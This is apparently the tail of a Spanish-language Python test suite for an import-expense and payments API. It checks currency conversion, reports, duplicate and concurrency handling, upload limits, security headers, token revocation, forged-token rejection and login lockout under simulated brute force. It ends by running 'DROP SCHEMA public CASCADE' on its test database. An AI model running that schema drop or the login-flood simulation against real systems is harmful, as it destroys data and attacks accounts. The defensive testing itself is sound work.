print("\n=========== Z) CIFRAS CORRECTAS EN EXCEL, ESTADO DE CUENTA Y REPORTES ===========")
m_r = mk_maestro("F-Z1"); d_r = mk_dam(m_r, "DAM-Z1")
g_r1 = mk_gasto(d_r, c_otro.id_concepto, 100, "USD", doc_n="F009-91")      # USD 100 pagado con S/ 300 a TC 3.00
g_r2 = mk_gasto(d_r, c_otro.id_concepto, 100, "USD", doc_n="F009-92")      # USD 100 sin pagar
v_r = mk_voucher(1000, "PEN", num="OP-ZC1")
r_r0 = pagar2(g_r1, v_r["id_voucher"], "300.00", "PEN", "3.00")
rx = c.get("/gastos/exportar", params={"search": num_dam("DAM-Z1")}, headers=H["audi"])
fila_r1 = fila_r2 = None
if rx.status_code == 200:
    for ws in openpyxl.load_workbook(io.BytesIO(rx.content)).worksheets:
        cab = [str(x.value) for x in ws[1]] if ws.max_row else []
        if "Total Pagado" in cab and "N° Documento Gasto" in cab:
            ip, isal, idoc = cab.index("Total Pagado"), cab.index("Saldo Pendiente"), cab.index("N° Documento Gasto")
            for fila in ws.iter_rows(min_row=2, values_only=True):
                if fila[idoc] == "F009-91": fila_r1 = (float(fila[ip]), float(fila[isal]))
                if fila[idoc] == "F009-92": fila_r2 = (float(fila[ip]), float(fila[isal]))
chk("Z1", "El Excel de gastos convierte los pagos a la moneda del gasto: USD 100 pagado con S/ 300 (TC 3.00) -> pagado 100.00 y saldo 0.00; el no pagado queda 0 / 100",
    r_r0.status_code == 200 and fila_r1 == (100.0, 0.0) and fila_r2 == (0.0, 100.0), f"pago={r_r0.status_code} {det(r_r0)} fila1={fila_r1} fila2={fila_r2}")

r_ec = c.get(f"/maestros/{m_r}/estado_cuenta", params={"tipo_cambio_referencial": "3.80"}, headers=H["audi"])
j_ec = r_ec.json() if r_ec.status_code == 200 else {}
chk("Z2", "Estado de cuenta: lo pagado se mide con la regla única (USD 100 de USD 200 = 50%), sin importar la moneda del pago",
    r_ec.status_code == 200 and float(j_ec.get("total_general_gastos_pen", 0)) == 760.0 and float(j_ec.get("total_general_pagado_pen", 0)) == 380.0
    and float(j_ec.get("porcentaje_amortizado", 0)) == 50.0,
    f"{r_ec.status_code} gastos={j_ec.get('total_general_gastos_pen')} pagado={j_ec.get('total_general_pagado_pen')} %={j_ec.get('porcentaje_amortizado')}")

# Avance de pagos: el saldo pendiente descuenta lo ya amortizado y no mezcla monedas
g_r3 = mk_gasto(d_r, c_otro.id_concepto, 300, "PEN", doc_n="F009-93")
v_r3 = mk_voucher(1000, "PEN", num="OP-ZC2")
r_r3 = pagar2(g_r3, v_r3["id_voucher"], "100.00", "PEN", "1.00")
r_kpi = c.get(f"/maestros/{m_r}/kpi-gastos", headers=H["audi"])
saldos_kpi = []
if r_kpi.status_code == 200:
    for etapa in r_kpi.json().get("etapas", {}).values():
        if isinstance(etapa, dict):
            for item in etapa.get("checklist", []):
                if item.get("saldos_por_moneda"): saldos_kpi.append(item["saldos_por_moneda"])
chk("Z3", "Avance de pagos: el saldo pendiente descuenta lo ya pagado y se informa por moneda (USD 100 y S/ 200 pendientes en el mismo concepto, sin sumarlos)",
    r_r3.status_code == 200 and r_kpi.status_code == 200 and {"USD": 100.0, "PEN": 200.0} in saldos_kpi,
    f"{r_kpi.status_code} {saldos_kpi}")

# Reportes: el gasto creado HOY aparece cuando la fecha final es hoy
hoy_r = str(datetime.date.today())
rg = c.get("/reportes/analytics-cockpit", params={"fecha_inicio": hoy_r, "fecha_fin": hoy_r}, headers=H["admin"])
rg_sin = c.get("/reportes/analytics-cockpit", params={"fecha_inicio": hoy_r, "fecha_fin": str(datetime.date.today() - datetime.timedelta(days=1))}, headers=H["admin"])
def total_deuda(resp):
    sem = (resp.json() or {}).get("semaforo_tesoreria", {}) if resp.status_code == 200 else {}
    return float(sem.get("usd", {}).get("total_deuda", 0)) + float(sem.get("pen", {}).get("total_deuda", 0))
chk("Z4", "Reportes con fecha final = hoy incluyen lo registrado hoy (antes se excluía todo el último día)",
    rg.status_code == 200 and total_deuda(rg) > 0 and total_deuda(rg_sin) == 0,
    f"hoy..hoy={rg.status_code} deuda={total_deuda(rg)} / rango vacío deuda={total_deuda(rg_sin)}")

# ==========================================
# Y) INTEGRIDAD: DUPLICADOS EN LA BASE Y BLOQUEOS AL ANULAR
# ==========================================
print("\n=========== Y) INTEGRIDAD: DUPLICADOS EN LA BASE Y BLOQUEOS ===========")
import routers.finanzas as _rf
m_y = mk_maestro("F-Y1"); d_y = mk_dam(m_y, "DAM-Y1")
v_y1 = mk_voucher(50, "USD", num="OP-YD1")
g_y1 = mk_gasto(d_y, c_otro.id_concepto, 10, "USD", doc_n="F009-95")
# Se desactiva la revisión previa de la aplicación para imitar a dos personas guardando a la vez:
# entonces es la propia base la que debe rechazar el duplicado, con el mismo aviso claro.
_orig_voucher, _orig_gasto = _rf.validar_voucher_unico, _rf._rechazar_documento_repetido
_rf.validar_voucher_unico = lambda *a, **k: None
_rf._rechazar_documento_repetido = lambda *a, **k: None
try:
    r_y1 = c.post("/vouchers/", json={"banco_id": banco.id_banco, "id_importador": imp.id_importador, "numero_operacion": " op-yd1 ",
                                       "monto_total": "50", "moneda": "USD", "fecha_transferencia": str(datetime.date.today())}, headers=H["teso"])
    r_y2 = c.post("/gastos/", json={"id_dam": d_y, "id_concepto": c_otro.id_concepto, "id_proveedor": prov.id_proveedor, "id_tipo_doc": doc.id_tipo_doc,
                                     "monto_original": "10", "moneda": "USD", "numero_documento": "F009-95"}, headers=H["logi"])
finally:
    _rf.validar_voucher_unico, _rf._rechazar_documento_repetido = _orig_voucher, _orig_gasto
db.expire_all()
n_vouchers_y = db.query(models.VoucherBancario).filter(models.VoucherBancario.banco_id == banco.id_banco,
                                                       models.VoucherBancario.numero_operacion.ilike("%op-yd1%")).count()
n_gastos_y = db.query(models.RegistroGasto).filter_by(id_dam=d_y, numero_documento="F009-00000095").count() + \
             db.query(models.RegistroGasto).filter_by(id_dam=d_y, numero_documento="F009-95").count()
chk("Y1", "Dos personas guardando a la vez no duplican un depósito ni una factura: la base rechaza el segundo con el aviso de duplicidad (índices únicos)",
    r_y1.status_code == 400 and "Duplicidad" in det(r_y1) and r_y2.status_code == 400 and "Duplicidad" in det(r_y2)
    and n_vouchers_y == 1 and n_gastos_y == 1,
    f"voucher={r_y1.status_code} {det(r_y1)[:50]} gasto={r_y2.status_code} {det(r_y2)[:50]} vouchers={n_vouchers_y} gastos={n_gastos_y}")

# Anular el mismo pago desde dos puestos a la vez: solo una anulación vale y el saldo del voucher se devuelve UNA vez
g_y2 = mk_gasto(d_y, c_otro.id_concepto, 100, "USD", doc_n="F009-96")
v_y2 = mk_voucher(500, "USD", num="OP-YD2")
r_y3 = pagar2(g_y2, v_y2["id_voucher"], 100, "USD")
id_pago_y = r_y3.json().get("id_pago")
def anular_hilo(_):
    cliente = TestClient(main.app)
    return cliente.request("DELETE", f"/pagos/{id_pago_y}", json={"motivo": "Prueba Y2: anulación simultánea"}, headers=H["teso"]).status_code
with concurrent.futures.ThreadPoolExecutor(max_workers=2) as pool:
    codigos_y = sorted(pool.map(anular_hilo, range(2)))
db.expire_all()
saldo_y = db.get(models.VoucherBancario, v_y2["id_voucher"]).saldo_disponible
chk("Y2", "Anular el mismo pago desde dos puestos a la vez: una anulación vale (200), la otra se rechaza (404) y el voucher recupera su saldo una sola vez",
    r_y3.status_code == 200 and codigos_y == [200, 404] and Decimal(str(saldo_y)) == Decimal("500.00")
    and db.get(models.RegistroGasto, g_y2).estado_pago == "PENDIENTE",
    f"pago={r_y3.status_code} anulaciones={codigos_y} saldo_voucher={saldo_y}")

# Editar un gasto mientras se le registra un pago: la edición espera y ve el estado ya pagado (no lo deja editar el monto)
g_y3 = mk_gasto(d_y, c_otro.id_concepto, 40, "USD", doc_n="F009-97")
v_y3 = mk_voucher(100, "USD", num="OP-YD3")
def pagar_y(_):
    return TestClient(main.app).post("/pagos/", json={"id_gasto": g_y3, "voucher_id": v_y3["id_voucher"], "moneda": "USD", "importe": "40.00",
                                                       "tipo_cambio": "1.00", "pago_moneda_cruzada": False}, headers=H["teso"]).status_code
def editar_y(_):
    return TestClient(main.app).put(f"/gastos/{g_y3}", json={"monto_original": "55.00"}, headers=H["logi"]).status_code
with concurrent.futures.ThreadPoolExecutor(max_workers=2) as pool:
    f_pago, f_edit = pool.submit(pagar_y, 0), pool.submit(editar_y, 0)
    cod_pago, cod_edit = f_pago.result(), f_edit.result()
db.expire_all()
gy3 = db.get(models.RegistroGasto, g_y3)
coherente = (gy3.estado_pago == "PAGADO" and Decimal(str(gy3.monto_original)) == Decimal("40.00") and cod_edit in (403, 200)) \
    or (Decimal(str(gy3.monto_original)) == Decimal("55.00") and gy3.estado_pago in ("PENDIENTE", "PARCIAL", "PAGADO"))
chk("Y3", "Pago y edición del monto del mismo gasto a la vez: el resultado es coherente (o se rechaza la edición, o el pago se hizo sobre el monto nuevo), sin error 500",
    cod_pago in (200, 400) and cod_edit in (200, 403) and coherente,
    f"pago={cod_pago} edición={cod_edit} monto={gy3.monto_original} estado={gy3.estado_pago}")

# ==========================================
# X) PROTECCIONES RÁPIDAS: CARGA MASIVA, FECHAS FUTURAS Y CABECERAS
# ==========================================
print("\n=========== X) CARGA MASIVA ACOTADA, FECHAS FUTURAS Y CABECERAS ===========")
def subir_crudo(nombre, contenido, catalogo="conceptos"):
    return c.post(f"/admin/carga-masiva?catalogo={catalogo}", files={"archivo": (nombre, contenido, "application/octet-stream")}, headers=H["admin"])
r_x1 = subir_crudo("falso.xlsx", b"esto no es un excel")
r_x2 = subir_crudo("enorme.xlsx", b"PK\x03\x04" + b"0" * (5 * 1024 * 1024 + 10))
r_x3 = subir_crudo("datos.csv", b"nombre\nA")
chk("X1", "Carga masiva: rechaza un archivo que no es Excel (400), uno de más de 5 MB (413) y una extensión no admitida (400), sin exponer detalles internos",
    r_x1.status_code == 400 and r_x2.status_code == 413 and r_x3.status_code == 400 and "Traceback" not in r_x1.text,
    f"{r_x1.status_code} {r_x2.status_code} {r_x3.status_code} {det(r_x1)}")

libro_x = openpyxl.Workbook(); hoja_x = libro_x.active; hoja_x.append(["nombre_concepto", "descripcion", "tipo_gasto"])
for i in range(5001):
    hoja_x.append([f"CONCEPTO X{i}", None, "FIJO_DESPACHO"])
buf_x = io.BytesIO(); libro_x.save(buf_x)
r_x4 = subir_crudo("muchas.xlsx", buf_x.getvalue())
chk("X2", "Carga masiva: rechaza un Excel con más de 5,000 filas (400)", r_x4.status_code == 400 and "5000" in det(r_x4), f"{r_x4.status_code} {det(r_x4)}")

m_x = mk_maestro("F-X1"); d_x = mk_dam(m_x, "DAM-X1")
g_x = mk_gasto(d_x, c_otro.id_concepto, 100, "USD", doc_n="F009-X1")
v_x = mk_voucher(1000, "USD", num="OP-X1")
manana = str(datetime.date.today() + datetime.timedelta(days=1))
r_x5 = pagar2(g_x, v_x["id_voucher"], "10.00", "USD", "1.00", extra=None) if False else c.post("/pagos/", json={"id_gasto": g_x, "voucher_id": v_x["id_voucher"], "moneda": "USD", "importe": "10.00", "tipo_cambio": "1.00", "pago_moneda_cruzada": False, "monto_moneda_origen": None, "fecha_pago": manana}, headers=H["teso"])
chk("X3", "Un pago con fecha futura se rechaza (400)", r_x5.status_code == 400 and "futura" in det(r_x5), f"{r_x5.status_code} {det(r_x5)}")

r_x6 = c.get("/maestros/", headers=H["admin"])
chk("X4", "Las respuestas de la API llevan cabeceras de seguridad y no se guardan en caché",
    r_x6.headers.get("x-content-type-options") == "nosniff" and r_x6.headers.get("x-frame-options") == "DENY"
    and r_x6.headers.get("cache-control") == "no-store" and r_x6.headers.get("referrer-policy") == "no-referrer",
    str(dict(r_x6.headers)))

# ==========================================
# W) SESIONES: SALIR REVOCA EL TOKEN, BLOQUEO POR INTENTOS, TOKENS INCOMPLETOS
# ==========================================
print("\n=========== W) SESIONES Y BLOQUEO DE CUENTA ===========")
limiter.enabled = False
r_w0 = anon.post("/login", data={"username": "teso", "password": "Clave123!"}, headers={"X-Auth-Mode": "bearer"})
tok_w = {"Authorization": "Bearer " + r_w0.json()["access_token"]}
antes_w = c.get("/me", headers=tok_w).status_code
c.post("/logout", headers=tok_w)
despues_w = c.get("/me", headers=tok_w)
chk("W1", "Salir revoca el token: copiado y reusado después, ya no vale (401)", antes_w == 200 and despues_w.status_code == 401 and "cerrada" in det(despues_w), f"{antes_w} -> {despues_w.status_code} {det(despues_w)}")

sin_iat = _jwt.encode({"sub": "teso", "exp": datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(minutes=5)}, _SK, algorithm=_ALG)
r_w2 = c.get("/me", headers={"Authorization": "Bearer " + sin_iat})
chk("W2", "Un token sin fecha de emisión se rechaza (401)", r_w2.status_code == 401, f"{r_w2.status_code}")

malos = [anon.post("/login", data={"username": "teso2", "password": "incorrecta"}).status_code for _ in range(5)]
r_w3 = anon.post("/login", data={"username": "teso2", "password": "ClaveSegura123"}, headers={"X-Auth-Mode": "bearer"})
chk("W3", "Tras 5 contraseñas erróneas seguidas la cuenta se bloquea (429), aun con la contraseña correcta", malos == [401] * 5 and r_w3.status_code == 429 and "bloqueada" in det(r_w3), f"{malos} -> {r_w3.status_code} {det(r_w3)}")

id_teso2 = db.query(models.Usuario).filter_by(username="teso2").first().id_usuario
r_w4a = c.put(f"/usuarios/{id_teso2}/clave", json={"password": "Otra-Clave-77"}, headers=H["admin"])
r_w4b = anon.post("/login", data={"username": "teso2", "password": "Otra-Clave-77"}, headers={"X-Auth-Mode": "bearer"})
chk("W4", "El Administrador desbloquea la cuenta restableciendo la contraseña", r_w4a.status_code == 200 and r_w4b.status_code == 200, f"{r_w4a.status_code} {det(r_w4a)} / {r_w4b.status_code}")

# W6: intentos fallidos SIMULTÁNEOS (varios a la vez, como un script o un doble clic) también cuentan todos
r_w6u = c.post("/usuarios/", json={"id_rol": 3, "username": "rafaga.login", "email": "rafaga@empresa.pe", "password": "ClaveSegura123"}, headers=H["admin"])
def mal_login(_):
    return _TC(main.app).post("/login", data={"username": "rafaga.login", "password": "incorrecta"}).status_code
with concurrent.futures.ThreadPoolExecutor(max_workers=8) as pool_w:
    codigos_w6 = list(pool_w.map(mal_login, range(8)))
r_w6 = anon.post("/login", data={"username": "rafaga.login", "password": "ClaveSegura123"}, headers={"X-Auth-Mode": "bearer"})
chk("W6", "8 contraseñas erróneas a la vez cuentan todas: después la cuenta queda bloqueada (429), aun con la contraseña correcta",
    r_w6u.status_code == 200 and r_w6.status_code == 429, f"{codigos_w6} -> {r_w6.status_code} {det(r_w6)}")

from services.sunat import consultar_ruc, ErrorConsultaRuc
import requests as _rq
class _Resp:
    def __init__(self, codigo, cuerpo=None, json_ok=True): self.status_code, self._c, self._ok = codigo, cuerpo, json_ok
    def json(self):
        if not self._ok: raise ValueError("no es JSON")
        return self._c
def _consulta_con(resp):
    original = _rq.get; os.environ["SUNAT_API_TOKEN"] = "x"; _rq.get = lambda *a, **k: resp
    try: consultar_ruc("20100070970")
    except ErrorConsultaRuc as e: return e.status_code
    finally: _rq.get = original
    return None
codigos_w = (_consulta_con(_Resp(401)), _consulta_con(_Resp(200, json_ok=False)), _consulta_con(_Resp(200, {"success": True, "data": None})))
chk("W5", "Consulta de RUC: un 401 del proveedor o una respuesta ilegible se informan como 502 (no cierran la sesión); datos vacíos no rompen",
    codigos_w[0] == 502 and codigos_w[1] == 502 and codigos_w[2] == 400, f"{codigos_w}")

# W7: intentos fallidos de login quedan registrados en Auditoría (sin guardar nunca la contraseña)
clave_secreta_w7 = "ClaveSecretaNoDebeQuedarEnBitacora99"
r_w7a = anon.post("/login", data={"username": "usuario.desconocido.w7", "password": clave_secreta_w7})
r_w7b = c.get("/auditoria/", params={"tabla": "usuarios", "accion": "LOGIN FALLIDO", "limit": 50}, headers=H["audi"])
logs_w7 = r_w7b.json() if r_w7b.status_code == 200 else []
log_desc = [e for e in logs_w7 if "usuario.desconocido.w7" in (e.get("detalles") or "")]
log_teso = [e for e in logs_w7 if "teso2" in (e.get("detalles") or "")]
sin_fuga_clave = all(clave_secreta_w7 not in (e.get("detalles") or "") for e in logs_w7)
chk("W7", "Logins fallidos (usuario inexistente, clave errónea y bloqueo) se registran en Auditoría sin filtrar la contraseña",
    r_w7a.status_code == 401 and r_w7b.status_code == 200 and bool(log_desc) and log_desc[0].get("id_usuario") is None
    and "usuario.desconocido.w7" in (log_desc[0].get("resumen_legible") or "") and bool(log_teso) and sin_fuga_clave,
    f"401={r_w7a.status_code} desc={len(log_desc)} teso2={len(log_teso)} sin_clave={sin_fuga_clave}")

# W8: ruta obsoleta autorizar-levante cerrada y aforo_realizado no se puede inyectar saltándose la máquina de estados
m_w8 = mk_maestro("F-W8"); d_w8 = mk_dam(m_w8, "DAM-W8", "ROJO")
r_w8a = c.put(f"/maestros/{m_w8}/autorizar-levante", headers=H["logi"])
r_w8b = c.put(f"/dams/{d_w8}", json={"aforo_realizado": True}, headers=H["logi"])
chk("W8", "Ruta obsoleta autorizar-levante eliminada (404) y Logística no puede inyectar aforo_realizado directo",
    r_w8a.status_code == 404 and r_w8b.status_code == 200 and not dam(d_w8).aforo_realizado,
    f"autorizar_levante={r_w8a.status_code} aforo={dam(d_w8).aforo_realizado}")

# REP1 y REP2: cobertura exacta de reportes, sábana consolidada, liquidación de contenedor y KPI de gastos
import io as _io
import openpyxl as _openpyxl
r_imp_rep = c.post("/importadores/", json={"nombre": "IMPORTADOR REP SAC", "ruc": "20100000033"}, headers=H["admin"])
id_imp_rep = r_imp_rep.json()["id_importador"]
r_c_post = c.post("/conceptos/", json={"nombre": "ALMACENAJE REP", "tipo_gasto": "POST_LEVANTE", "clase_aduanera": "NINGUNA"}, headers=H["admin"])
id_c_post = r_c_post.json()["id_concepto"]
r_m_rep = c.post("/maestros/", json={
    "numero_factura": "F-REP1", "id_importador": id_imp_rep, "tipo_valor": "DEFINITIVO",
    "fob_usd": "1000.00", "flete_usd": "200.00", "cfr_usd": "1200.00",
}, headers=H["logi"])
m_rep = r_m_rep.json()["id_maestro"]
d_rep = mk_dam(m_rep, "DAM-REP1", "VERDE")
hoy_rep = datetime.date.today()
g_rep_usd = c.post("/gastos/", json={
    "id_dam": d_rep, "id_concepto": c_otro.id_concepto, "id_proveedor": prov.id_proveedor,
    "id_tipo_doc": doc.id_tipo_doc, "monto_original": "500.00", "moneda": "USD",
    "numero_documento": "F777-00000001", "fecha_emision": str(hoy_rep - datetime.timedelta(days=40)),
}, headers=H["logi"]).json()["id_gasto"]
g_rep_pen = c.post("/gastos/", json={
    "id_dam": d_rep, "id_concepto": id_c_post, "id_proveedor": prov.id_proveedor,
    "id_tipo_doc": doc.id_tipo_doc, "monto_original": "380.00", "moneda": "PEN",
    "numero_documento": "F777-00000002", "fecha_emision": str(hoy_rep - datetime.timedelta(days=10)),
}, headers=H["logi"]).json()["id_gasto"]
v_rep = mk_voucher("1000.00", "USD", importador=id_imp_rep, num="OP-REP1")
pagar2(g_rep_usd, v_rep["id_voucher"], "200.00", "USD", "1.00")

r_cockpit = c.get("/reportes/analytics-cockpit", params={"id_importador": id_imp_rep, "tipo_cambio_referencial": "3.800"}, headers=H["audi"])
ck = r_cockpit.json() if r_cockpit.status_code == 200 else {}
r_sabana = c.get("/reportes/sabana-liquidaciones/exportar", params={"id_importador": id_imp_rep, "tipo_cambio_referencial": "3.800"}, headers=H["audi"])
filas_sabana = 0
if r_sabana.status_code == 200:
    wb_s = _openpyxl.load_workbook(_io.BytesIO(r_sabana.content))
    ws_s = wb_s.active
    filas_sabana = sum(1 for row in ws_s.iter_rows(values_only=True) if any(cell == "F-REP1" for cell in row))
chk("REP1", "Cockpit analítico y Excel Sábana Consolidada cuadran pipeline, semáforo de deuda y etapas a TC 3.800",
    r_cockpit.status_code == 200 and r_sabana.status_code == 200 and filas_sabana == 2
    and ck.get("pipeline_logistico", {}).get("total_contenedores") == 1
    and ck.get("semaforo_tesoreria", {}).get("usd", {}).get("MAS_DE_30_DIAS") == 300.0
    and ck.get("semaforo_tesoreria", {}).get("pen", {}).get("DE_8_A_30_DIAS") == 380.0
    and ck.get("distribucion_etapas", {}).get("FIJO_DESPACHO", {}).get("total_equiv_usd") == 500.0
    and ck.get("distribucion_etapas", {}).get("POST_LEVANTE", {}).get("total_equiv_usd") == 100.0,
    f"cockpit={r_cockpit.status_code} sabana={r_sabana.status_code} filas={filas_sabana} sem={ck.get('semaforo_tesoreria')} etapas={ck.get('distribucion_etapas')}")

r_liq = c.get(f"/maestros/{m_rep}/liquidacion-gastos", params={"tipo_cambio_referencial": "3.800"}, headers=H["audi"])
liq = r_liq.json() if r_liq.status_code == 200 else {}
r_liq_x = c.get(f"/maestros/{m_rep}/liquidacion-gastos/exportar", params={"tipo_cambio_referencial": "3.800"}, headers=H["audi"])
filas_liq = 0
if r_liq_x.status_code == 200:
    wb_l = _openpyxl.load_workbook(_io.BytesIO(r_liq_x.content))
    ws_l = wb_l.active
    filas_liq = sum(1 for row in ws_l.iter_rows(values_only=True) if any(cell == "F-REP1" for cell in row))
r_kpi = c.get(f"/maestros/{m_rep}/kpi-gastos", headers=H["audi"])
kpi = r_kpi.json().get("kpis", {}) if r_kpi.status_code == 200 else {}
tot_c = liq.get("totales", {}).get("consolidado_usd", {})
chk("REP2", "Liquidación de contenedor (JSON + Excel) y KPI de gastos cuadran totales, saldos y costo CFR+gastos",
    r_liq.status_code == 200 and r_liq_x.status_code == 200 and r_kpi.status_code == 200 and filas_liq == 2
    and liq.get("totales", {}).get("usd") == {"original": 500.0, "pagado": 200.0, "saldo": 300.0}
    and liq.get("totales", {}).get("pen") == {"original": 380.0, "pagado": 0.0, "saldo": 380.0}
    and tot_c == {"total_gastos": 600.0, "total_pagado": 200.0, "saldo_pendiente": 400.0, "costo_total_embarque_cfr_gastos": 1800.0}
    and kpi.get("POST_LEVANTE", {}).get("total") == 1 and kpi.get("POST_LEVANTE", {}).get("pendientes") == 1,
    f"liq={r_liq.status_code} xlsx={r_liq_x.status_code} filas={filas_liq} tot={liq.get('totales')} kpi_post={kpi.get('POST_LEVANTE')}")

limiter.enabled = True

fallas = [x for x in R if not x[2]]
print(f"\nRESUMEN TOTAL: {len(R)-len(fallas)}/{len(R)} pruebas pasan." + (" Fallan: " + ", ".join(x[0] for x in fallas) if fallas else ""))

# ==========================================
# 5. LIMPIEZA FINAL DE LA BASE DE PRUEBAS
# ==========================================
db.close()
if os.environ.get("CONSERVAR_BASE_PRUEBAS") == "1":
    # Útil para depurar: deja los datos generados por la batería en la base de pruebas
    print(f"\n[LIMPIEZA FINAL] Omitida (CONSERVAR_BASE_PRUEBAS=1): los datos quedan en {db_name}.")
else:
    print(f"\n[LIMPIEZA FINAL] Limpiando la base de datos {db_name} ...")
    with engine_clean.connect() as conn:
        conn.execute(text("DROP SCHEMA public CASCADE; CREATE SCHEMA public;"))
    print("✅ [LIMPIEZA FINAL] Esquema public limpiado.")

# Código de salida distinto de cero si alguna verificación falló (lo usan pytest y la integración continua)
sys.exit(1 if fallas else 0)
